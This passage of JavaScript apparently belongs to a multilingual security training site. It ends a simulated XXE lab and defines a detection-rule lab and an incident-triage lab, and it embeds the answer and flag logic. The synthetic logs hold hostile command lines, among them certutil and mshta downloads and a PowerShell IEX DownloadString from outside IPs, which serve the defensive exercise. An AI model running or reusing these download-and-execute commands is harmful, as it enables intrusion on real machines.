        var mm=/^file:\/\/(\/.*)$/.exec(u);ents[n]=mm&&FILES[mm[1]]!==undefined?FILES[mm[1]]:"";log.push("entity &"+n+"; → SYSTEM "+u+(mm&&FILES[mm[1]]!==undefined?" (read "+FILES[mm[1]].length+" bytes)":" (cannot read)"));return m});
      body.replace(/<!ENTITY\s+(\w+)\s+["']([^"']*)["']\s*>/gi,function(m,n,v){ents[n]=v;log.push("entity &"+n+"; → \""+v+"\"");return m});
      xml=xml.replace(/<!DOCTYPE[\s\S]*?\]\s*>/i,"");
    }
    xml=xml.replace(/&(\w+);/g,function(m,n){return["lt","gt","amp","quot","apos"].indexOf(n)>-1?m:(ents[n]!==undefined?ents[n].replace(/&/g,"&amp;").replace(/</g,"&lt;"):m)});
    var d=new DOMParser().parseFromString(xml,"application/xml");
    if(d.querySelector("parsererror")){O.textContent="400 Bad Request\nXML parse error";Lg.textContent=log.join("\n")||"parse error";return}
    var g=function(t){var e=d.getElementsByTagName(t)[0];return e?e.textContent:""};
    O.textContent="200 OK\nOrder accepted\n  product: "+g("product")+"\n  quantity: "+g("qty")+"\n  note: "+g("note");
    Lg.textContent=log.length?log.join("\n"):"no DTD · plain document";
  };
}});

/* ============ LAB 21: write a detection rule ============ */
L.push({id:"detect",cat:"defense",diff:3,pts:150,icon:"🧪",
t:{
en:{n:"Write a Detection Rule",b:"Endpoint logs contain a phishing attack: Office documents spawning shells. Write a query that catches every malicious process and no legitimate one.",h:["Look at the parent and process columns. Which Office programs start a command interpreter?","Office apps: winword.exe, excel.exe, outlook.exe. Shells and script hosts: powershell.exe, cmd.exe, wscript.exe, mshta.exe.","Combine the groups with parentheses: (parent = '…' OR …) AND (process = '…' OR …). A rule that only looks at powershell.exe or at -enc will flag legitimate admins."],l:"Good detections describe behaviour, not just names: an Office process spawning a shell is rare in normal work. Test every rule against benign data, measure false positives and false negatives, and tune it before it reaches the SOC queue."},
ar:{n:"اكتب قاعدة كشف",b:"سجلات الأجهزة تحوي هجوم تصيّد: مستندات أوفيس تشغّل صدفات. اكتب استعلامًا يلتقط كل عملية خبيثة ولا يلتقط أي عملية مشروعة.",h:["انظر عمودي parent وprocess. أي برامج أوفيس تشغّل مفسّر أوامر؟","برامج أوفيس: winword.exe وexcel.exe وoutlook.exe. والصدفات ومضيفات السكربت: powershell.exe وcmd.exe وwscript.exe وmshta.exe.","اجمع المجموعتين بأقواس: (parent = '…' OR …) AND (process = '…' OR …). والقاعدة التي تنظر إلى powershell.exe فقط أو إلى -enc ستُنبّه على مدراء شرعيين."],l:"الكشف الجيد يصف السلوك لا الأسماء فقط: عملية أوفيس تشغّل صدفة نادرة في العمل الطبيعي. اختبر كل قاعدة على بيانات سليمة، وقِس الإيجابيات الكاذبة والسلبيات الكاذبة، وضبطها قبل أن تصل إلى طابور SOC."},
fr:{n:"Écrire une règle de détection",b:"Les journaux des postes contiennent une attaque de phishing : des documents Office lancent des shells. Écrivez une requête qui attrape chaque processus malveillant et aucun légitime.",h:["Regardez les colonnes parent et process. Quels programmes Office lancent un interpréteur de commandes ?","Programmes Office : winword.exe, excel.exe, outlook.exe. Shells et hôtes de scripts : powershell.exe, cmd.exe, wscript.exe, mshta.exe.","Combinez les groupes avec des parenthèses : (parent = '…' OR …) AND (process = '…' OR …). Une règle sur powershell.exe seul ou sur -enc alertera sur des admins légitimes."],l:"Une bonne détection décrit un comportement, pas seulement des noms : un processus Office qui lance un shell est rare au quotidien. Testez chaque règle sur des données saines, mesurez faux positifs et faux négatifs et ajustez avant qu’elle n’atteigne la file du SOC."},
es:{n:"Escribe una regla de detección",b:"Los registros de los equipos contienen un ataque de phishing: documentos de Office que lanzan shells. Escribe una consulta que capture todos los procesos maliciosos y ninguno legítimo.",h:["Mira las columnas parent y process. ¿Qué programas de Office lanzan un intérprete de comandos?","Programas de Office: winword.exe, excel.exe, outlook.exe. Shells y hosts de scripts: powershell.exe, cmd.exe, wscript.exe, mshta.exe.","Combina los grupos con paréntesis: (parent = '…' OR …) AND (process = '…' OR …). Una regla solo sobre powershell.exe o -enc alertará sobre administradores legítimos."],l:"Una buena detección describe comportamiento, no solo nombres: un proceso de Office que lanza un shell es raro en el trabajo normal. Prueba cada regla con datos benignos, mide falsos positivos y negativos y ajústala antes de que llegue a la cola del SOC."}},
mount:function(box,ctx){
  var R=H.rng(ctx.seed+"det"),ri=function(a,b){return a+Math.floor(R()*(b-a+1))},pick=function(a){return a[Math.floor(R()*a.length)]};
  var hosts=["fin-ws-"+ri(10,29),"hr-ws-"+ri(10,29),"dev-ws-"+ri(10,29),"sales-ws-"+ri(10,29),"ops-ws-"+ri(10,29)],users=["alice","bob","carol","dave","erin","frank"],rows=[],mal={},id=0;
  function add(parent,proc,cmd,bad){id++;var t=ri(8*3600,17*3600+1800),r={id:id,time:("0"+Math.floor(t/3600)).slice(-2)+":"+("0"+Math.floor(t%3600/60)).slice(-2)+":"+("0"+t%60).slice(-2),host:pick(hosts),user:pick(users),parent:parent,process:proc,cmdline:cmd};rows.push(r);if(bad)mal[id]=1}
  var enc=function(){return tag(ctx.seed,"e"+ri(1,99999),22)};
  for(var i=0;i<60;i++)add("explorer.exe",pick(["chrome.exe","notepad.exe","code.exe","teams.exe","excel.exe","winword.exe"]),"\"C:\\Program Files\\"+pick(["app","tools","office"])+"\\run.exe\"");
  for(i=0;i<9;i++)add("explorer.exe","powershell.exe",pick(["powershell.exe -NoProfile -File C:\\admin\\inventory.ps1","powershell.exe -enc "+enc()+"  # admin backup job","powershell.exe Get-Service"]));
  for(i=0;i<6;i++)add("explorer.exe","cmd.exe",pick(["cmd.exe /c ipconfig /all","cmd.exe /k cd C:\\dev"]));
  for(i=0;i<12;i++)add("services.exe","svchost.exe","svchost.exe -k netsvcs");
  for(i=0;i<7;i++)add("svchost.exe","cmd.exe","cmd.exe /c C:\\jobs\\nightly_backup.bat");
  for(i=0;i<5;i++)add("ccmexec.exe","powershell.exe","powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\deploy.ps1");
  for(i=0;i<5;i++)add("winword.exe","splwow64.exe","splwow64.exe 12288");
  for(i=0;i<4;i++)add("outlook.exe","chrome.exe","chrome.exe https://intranet.acme.example/news");
  for(i=0;i<3;i++)add("excel.exe","werfault.exe","werfault.exe -u -p 4120");
  add("winword.exe","powershell.exe","powershell.exe -nop -w hidden -enc "+enc(),1);
  add("excel.exe","cmd.exe","cmd.exe /c certutil -urlcache -f http://"+ri(40,200)+"."+ri(1,250)+".7.9/a.exe %TEMP%\\a.exe",1);
  add("outlook.exe","wscript.exe","wscript.exe C:\\Users\\Public\\invoice_"+ri(100,999)+".js",1);
  add("winword.exe","mshta.exe","mshta.exe http://"+ri(40,200)+"."+ri(1,250)+".3.4/x.hta",1);
  add("excel.exe","powershell.exe","powershell.exe -enc "+enc(),1);
  add("winword.exe","cmd.exe","cmd.exe /c whoami & net user & ipconfig",1);
  add("outlook.exe","powershell.exe","powershell.exe IEX(New-Object Net.WebClient).DownloadString('http://"+ri(40,200)+".9.9.1/s')",1);
  rows.sort(function(a,b){return a.time<b.time?-1:a.time>b.time?1:0});rows.forEach(function(r,k){r.id=k+1});
  // ids changed after sorting: rebuild malicious set by command signature
  var malSet={};rows.forEach(function(r){if(/^(winword|excel|outlook)\.exe$/.test(r.parent)&&/^(powershell|cmd|wscript|mshta)\.exe$/.test(r.process))malSet[r.id]=1});
  var nMal=Object.keys(malSet).length;
  box.innerHTML='<div class="app one"><div class="app-card"><h3>🧪 Detection engineering · process_creation</h3><p class="app-sub">Columns: id, time, host, user, parent, process, cmdline · '+rows.length+' events · '+nMal+' are malicious (but you are not told which).</p>'+
  '<label>Rule: WHERE <small>(= != LIKE AND OR NOT parentheses; strings in single quotes)</small><textarea class="code area" id="dtW" rows="3" spellcheck="false">process = \'powershell.exe\'</textarea></label><div class="row"><button class="abtn" id="dtR">Test rule</button></div><div id="dtM"></div><div class="tblw"><table class="tbl" id="dtT"></table></div></div></div>';
  var W=box.querySelector("#dtW"),T=box.querySelector("#dtT"),M=box.querySelector("#dtM");
  box.querySelector("#dtR").onclick=function(){
    var res;try{res=W.value.trim()?H.sqlWhere(W.value.trim(),rows):rows.slice()}catch(e){M.innerHTML='<div class="msg bad">Query error: '+esc(e.message)+"</div>";T.innerHTML="";return}
    var tp=0,fp=0,hit={};res.forEach(function(r){hit[r.id]=1;if(malSet[r.id])tp++;else fp++});var fn=nMal-tp;
    var ok=fp===0&&fn===0&&res.length>0;
    M.innerHTML='<div class="msg '+(ok?"ok":"bad")+'">Matched '+res.length+' events · caught '+tp+' / '+nMal+' malicious · false alarms: '+fp+" · missed: "+fn+(ok?'<br>Perfect rule!<br><span class="flag">'+esc(ctx.flag)+"</span>":(fp?" — too broad":" — too narrow"))+"</div>";
    T.innerHTML="<tr><th>id</th><th>time</th><th>host</th><th>parent</th><th>process</th><th>cmdline</th></tr>"+res.slice(0,40).map(function(r){return"<tr><td>"+r.id+"</td><td>"+r.time+"</td><td>"+esc(r.host)+"</td><td>"+esc(r.parent)+"</td><td>"+esc(r.process)+"</td><td>"+esc(r.cmdline.slice(0,70))+"</td></tr>"}).join("");
  };
}});

/* ============ LAB 22: incident triage ============ */
L.push({id:"triage",cat:"defense",diff:2,pts:100,icon:"🚨",
t:{
en:{n:"Incident Triage",b:"Five alerts landed in the SOC queue at once. Review the evidence, decide which are real attacks and which are false alarms, then pick the host to isolate first.",h:["Use the asset list: scanners and backup jobs that you own explain some noisy alerts.","A true positive has evidence of attacker behaviour (unusual process chain, impossible travel, data leaving to an unknown IP). A false positive has a known, benign cause.","Active data theft is the most urgent. Isolate the host that is sending data out before the one that was only infected."],l:"Triage means deciding fast and with evidence: confirm the alert against known assets, look for attacker behaviour, rate the impact and contain the most dangerous host first. Document why each alert was closed so detection rules can be tuned."},
ar:{n:"فرز الحوادث",b:"وصلت خمسة تنبيهات إلى طابور SOC دفعة واحدة. راجع الأدلة وقرّر أيّها هجوم حقيقي وأيّها إنذار كاذب، ثم اختر الجهاز الذي تعزله أولًا.",h:["استعمل قائمة الأصول: الماسحات الأمنية ومهام النسخ الاحتياطي التي تملكها تفسّر بعض التنبيهات المزعجة.","الإيجابي الحقيقي فيه دليل على سلوك مهاجم (سلسلة عمليات غير معتادة، سفر مستحيل، بيانات تخرج إلى IP مجهول). والكاذب له سبب معروف وحميد.","سرقة البيانات الجارية هي الأكثر إلحاحًا. اعزل الجهاز الذي يُرسل البيانات إلى الخارج قبل الجهاز الذي أُصيب فقط."],l:"الفرز يعني القرار السريع بالدليل: طابق التنبيه مع الأصول المعروفة، وابحث عن سلوك المهاجم، وقدّر الأثر، واحتوِ الجهاز الأخطر أولًا. وثّق سبب إغلاق كل تنبيه ليُضبط الكشف لاحقًا."},
fr:{n:"Triage d’incidents",b:"Cinq alertes sont arrivées d’un coup dans la file du SOC. Examinez les preuves, décidez lesquelles sont de vraies attaques et lesquelles des fausses alertes, puis choisissez l’hôte à isoler en premier.",h:["Utilisez la liste des actifs : scanners et sauvegardes que vous possédez expliquent certaines alertes bruyantes.","Un vrai positif montre un comportement d’attaquant (chaîne de processus inhabituelle, voyage impossible, données vers une IP inconnue). Un faux positif a une cause connue et bénigne.","Le vol de données en cours est le plus urgent. Isolez l’hôte qui envoie des données avant celui qui est seulement infecté."],l:"Le triage, c’est décider vite et sur preuves : confronter l’alerte aux actifs connus, chercher un comportement d’attaquant, évaluer l’impact et contenir d’abord l’hôte le plus dangereux. Documentez pourquoi chaque alerte est close pour ajuster la détection."},
es:{n:"Triaje de incidentes",b:"Cinco alertas llegaron a la vez a la cola del SOC. Revisa las pruebas, decide cuáles son ataques reales y cuáles falsas alarmas y elige qué equipo aislar primero.",h:["Usa la lista de activos: los escáneres y las copias de seguridad propios explican algunas alertas ruidosas.","Un verdadero positivo tiene pruebas de comportamiento de atacante (cadena de procesos inusual, viaje imposible, datos hacia una IP desconocida). Un falso positivo tiene una causa conocida y benigna.","El robo de datos en curso es lo más urgente. Aísla el equipo que está enviando datos antes que el que solo se infectó."],l:"El triaje es decidir rápido y con pruebas: contrastar la alerta con los activos conocidos, buscar comportamiento de atacante, valorar el impacto y contener primero el equipo más peligroso. Documenta por qué se cierra cada alerta para ajustar la detección."}},
mount:function(box,ctx){
  var R=H.rng(ctx.seed+"tri"),ri=function(a,b){return a+Math.floor(R()*(b-a+1))};
  var ws="fin-ws-"+ri(10,49),db="db-"+ri(1,9)+"-prod",web="web-"+ri(1,9)+"-dmz",hr="hr-ws-"+ri(10,49),scn="10.0."+ri(1,9)+"."+ri(20,60),ext="185."+ri(20,230)+"."+ri(1,254)+"."+ri(2,253),office="41.250."+ri(1,200)+"."+ri(2,250);
  var alerts=[
   {t:"Suspicious process chain",sev:"HIGH",host:ws,e:"time 09:14  host "+ws+"\nparent: winword.exe → child: powershell.exe -nop -w hidden -enc JABz…\noutbound connection to "+ext+":443 right after",tp:true},
   {t:"Port scan detected",sev:"MEDIUM",host:web,e:"time 02:00  source "+scn+" scanned 1,024 ports on "+web+"\nsource is listed in the asset inventory (scheduled job: weekly 02:00)",tp:false},
   {t:"Large outbound transfer",sev:"CRITICAL",host:db,e:"time 03:12  host "+db+" → "+ext+":443  4.2 GB in 11 minutes\ndestination not in any allow-list · database holds customer records",tp:true},
   {t:"Multiple failed logins then success",sev:"LOW",host:hr,e:"time 08:41  user bob: 3 failed logins, then success\nsource "+office+" (bob’s usual office IP, same device as every day)",tp:false},
   {t:"Impossible travel",sev:"HIGH",host:"VPN gateway",e:"time 10:02  user admin logged in from MA, then from RU 7 minutes later\nno VPN record for the second login · MFA not requested",tp:true}];
  var sel='<select data-v><option value="">— verdict —</option><option value="tp">True positive (real attack)</option><option value="fp">False positive (benign)</option></select>';
  box.innerHTML='<div class="app"><div class="app-card"><h3>🚨 SOC alert queue</h3><p class="app-sub">Review each alert and give a verdict.</p>'+alerts.map(function(a,i){return'<div class="alr"><h4>'+(i+1)+". "+esc(a.t)+'<span class="sev">'+a.sev+"</span></h4><pre class=\"code plain\">"+esc(a.e)+"</pre>"+sel.replace("data-v",'data-v="'+i+'"')+'<div class="qs" data-s="'+i+'"></div></div>'}).join("")+
  '</div><div class="app-card"><h3>🗂 Asset inventory</h3><pre class="code plain">'+esc(scn+"   vuln-scanner (weekly scan, 02:00)\n"+db+"      production database (customer data)\n"+ws+"   finance workstation\n"+hr+"    HR workstation\n"+web+"    public web server (DMZ)\n"+office+"  head-office NAT (known)")+'</pre>'+
  '<h3 style="margin-top:14px">🔒 Containment</h3><label>Which host do you isolate first?<select id="trH"><option value="">— choose —</option>'+[db,ws,web,hr].map(function(h){return"<option>"+esc(h)+"</option>"}).join("")+'</select></label><div class="row"><button class="abtn" id="trG">Submit triage</button></div><div id="trM"></div></div></div>';
  box.querySelector("#trG").onclick=function(){
    var ok=0;alerts.forEach(function(a,i){var v=box.querySelector('[data-v="'+i+'"]').value,s=box.querySelector('[data-s="'+i+'"]'),good=v&&((v==="tp")===a.tp);s.textContent=v?(good?"✓ correct":"✗ not quite"):"";s.className="qs "+(v?(good?"ok":"bad"):"");if(good)ok++});
    var hs=box.querySelector("#trH").value,hostOk=hs===db,m=box.querySelector("#trM");
    if(ok===alerts.length&&hostOk)msgBox(m,true,'Triage complete: three real attacks, two false alarms, and the exfiltrating database isolated first.<br><span class="flag">'+esc(ctx.flag)+"</span>");
    else msgBox(m,false,ok<alerts.length?"Some verdicts are wrong or missing.":"Verdicts are right, but think about what is most urgent to contain.");
  };
}});
})();
